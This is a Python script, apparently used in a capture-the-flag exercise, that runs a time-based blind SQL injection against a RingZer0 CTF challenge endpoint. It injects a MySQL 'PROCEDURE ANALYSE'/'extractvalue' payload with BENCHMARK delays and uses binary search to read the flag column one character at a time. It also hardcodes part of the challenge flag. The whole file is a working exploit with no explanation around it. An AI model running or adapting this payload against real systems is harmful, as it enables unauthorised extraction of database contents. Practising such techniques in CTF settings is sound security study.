#!/usr/bin/env python3
import string
import time
from urllib.parse import quote

import requests


BASE = "http://challenges.ringzer0ctf.com:10189/clients.php?max="
BENCH = 12000000
PREFIX = "1,1 PROCEDURE analyse((select extractvalue(rand(),concat(0x3a,(IF("
SUFFIX = f",BENCHMARK({BENCH},SHA1(1)),1))))),1)"
EXPR = "SELECT `fl4g` FROM `flag` LIMIT 0,1"


class Oracle:
    def __init__(self):
        self.s = requests.Session()
        self.s.headers["User-Agent"] = "codex-ctf-binary-value"
        self.threshold = 3.0

    def once(self, cond):
        url = BASE + quote(PREFIX + cond + SUFFIX, safe="")
        start = time.time()
        try:
            self.s.get(url, timeout=35)
            return time.time() - start
        except requests.RequestException as exc:
            print(f"[!] {exc}")
            time.sleep(1)
            return None

    def check(self, cond):
        t1 = self.once(cond)
        if t1 is None:
            t1 = self.once(cond)
        if t1 is None:
            return False
        if t1 <= self.threshold:
            print(f"[F] {cond} -> {t1:.2f}")
            return False
        t2 = self.once(cond)
        ok = t2 is not None and t2 > self.threshold
        print(f"[{'T' if ok else 'f?'}] {cond} -> {t1:.2f}, {t2 if t2 is not None else None}")
        return ok


def char_at(o, pos):
    lo, hi = 32, 126
    while lo < hi:
        mid = (lo + hi) // 2
        if o.check(f"ASCII(SUBSTR(({EXPR}),{pos},1))>{mid}"):
            lo = mid + 1
        else:
            hi = mid
    return chr(lo)


def main():
    o = Oracle()
    print("sanity true", o.check("1=1"))
    print("sanity false", o.check("1=2"))
    out = "FLAG-ic3z"
    print(f"[+] starting prefix={out!r}")
    for pos in range(len(out) + 1, 97):
        # End if length is definitely shorter than this position.
        if o.check(f"LENGTH(({EXPR}))<{pos}") and o.check(f"LENGTH(({EXPR}))<{pos}"):
            break
        ch = char_at(o, pos)
        out += ch
        print(f"[+] pos={pos} ascii={ord(ch)} ch={ch!r} out={out!r}", flush=True)
        if out.startswith("FLAG-") and len(out) > 10 and ch not in string.ascii_letters + string.digits + "-_":
            break
    print(f"[+] CANDIDATE={out}")


if __name__ == "__main__":
    main()
